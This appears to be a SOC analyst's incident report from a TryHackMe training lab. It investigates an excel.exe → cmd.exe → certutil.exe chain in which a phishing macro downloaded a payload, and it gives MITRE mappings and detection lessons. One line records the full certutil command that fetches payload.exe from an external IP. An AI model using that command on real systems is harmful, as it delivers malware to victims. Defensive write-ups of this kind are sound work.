# SOC Investigation Report — Suspicious Process Chain

## Case Information

- **Case ID:** CASE-002
- **Date:** 2026-12-10
- **Alert Name:** Suspicious Parent-Child Process Chain
- **Severity:** Critical
- **Category:** Endpoint / Process
- **Platform:** TryHackMe

## 1. Alert Overview

EDR flagged unusual process chain: `excel.exe` → `cmd.exe` → `certutil.exe` downloading external file.

## 2. Affected Entities

- **Host:** finance-pc-04
- **User:** m.smith
- **Process Chain:** `excel.exe` → `cmd.exe` → `certutil.exe`
- **Command:** `certutil.exe -urlcache -f http://185.x.x.x/payload.exe C:\Users\Public\payload.exe`
- **Remote IP:** 185.x.x.x (obfuscated)

## 3. Investigation

1. Confirmed process lineage via Event ID 4688
2. Extracted full command line of `certutil.exe`
3. Confirmed URL pointed to external IP (not Microsoft)
4. Checked Excel file origin — received via email (macro-enabled)
5. Analyzed macro code (obfuscated VBA) → spawned cmd

## 4. Findings

- Excel opened a macro-enabled document (`invoice.xlsm`)
- Macro executed `cmd.exe` → `certutil.exe` to download payload
- `certutil.exe` used as **LOLBin** to bypass AV
- Payload hash unknown to VirusTotal → likely custom malware

## 5. Analysis

This is a **macro-based malware delivery** chain:

- Phishing email → malicious macro → LOLBin download → payload execution
- Maps to MITRE ATT&CK:
  - T1566 — Phishing
  - T1204.002 — Malicious File
  - T1059.003 — Windows Command Shell
  - T1105 — Ingress Tool Transfer

## 6. Final Classification

- **Classification:** True Positive — Malware Execution
- **Reason:** Clear malicious chain with external download

## 7. Lessons Learned

- `certutil.exe` downloading from external URL = near-certain malicious
- `excel.exe` → `cmd.exe` chain is a strong detection rule
- Block macros from internet-sourced files (GPO)

## 8. References

- MITRE ATT&CK T1105
- Sigma rule: "Suspicious Certutil Download"
- TryHackMe Room: Suspicious Parent-Child Process
